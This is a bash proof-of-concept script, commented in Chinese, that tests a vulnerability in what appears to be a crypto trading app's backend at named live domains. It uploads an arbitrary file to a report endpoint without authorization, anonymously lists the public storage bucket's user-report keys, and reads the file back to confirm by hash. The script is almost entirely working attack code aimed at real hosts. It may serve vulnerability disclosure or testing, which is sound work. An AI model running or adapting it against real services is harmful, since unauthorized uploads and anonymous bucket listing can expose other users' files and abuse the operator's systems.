#!/usr/bin/env bash
# BitradeX 类 App 上报接口未授权上传 -> 公开桶回读 四步闭环
# 用法: BASE=https://app.bitradex.ai STATIC=https://static2.bitradex.co bash rpt_upload_probe.sh
set -u
BASE=${BASE:-https://app.bitradex.ai}
STATIC=${STATIC:-https://static2.bitradex.co}
UA=${UA:-"Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1"}
UID_H=${UID_H:-70000000001}
DEV=${DEV:-7AC38C1E-BFC8-486D-8FBE-5E2D5786FA9F}
MARK="PROBE-$(head -c 8 /dev/urandom | od -An -tx1 | tr -d ' \n')"
CURL="curl -sk --noproxy * -A $UA"

echo "[0] 判活 / 确认无鉴权"
$CURL -H "uid: $UID_H" -H "device-id: $DEV" "$BASE/v1/app/public/user/rpt/check"; echo

echo "[1] 上传（无 Authorization，任意字节，.zip + application/zip）"
printf '%s harmless upload test\n' "$MARK" > /tmp/probe_$MARK.zip
$CURL -H "uid: $UID_H" -H "device-id: $DEV" \
  -F "file=@/tmp/probe_$MARK.zip;type=application/zip" \
  "$BASE/v1/app/public/user/rpt/upload"; echo

echo "[2] 匿名列桶定位新键（时间戳前缀）"
PREFIX="app/user/rpt/$(date -u +%Y%m%d)_"
$CURL "$STATIC/?list-type=2&prefix=$PREFIX&max-keys=1000" \
  | tr '<' '\n' | grep -i '^Key>' | tail -5

echo "[3] 匿名回读 + sha256 对比"
LOCAL_SUM=$(sha256sum /tmp/probe_$MARK.zip | cut -d' ' -f1)
echo "local  sha256=$LOCAL_SUM"
echo "手工取上一步最新 Key，然后："
echo "  $CURL -o /tmp/got.zip -D - \"$STATIC/<KEY>\" && sha256sum /tmp/got.zip"
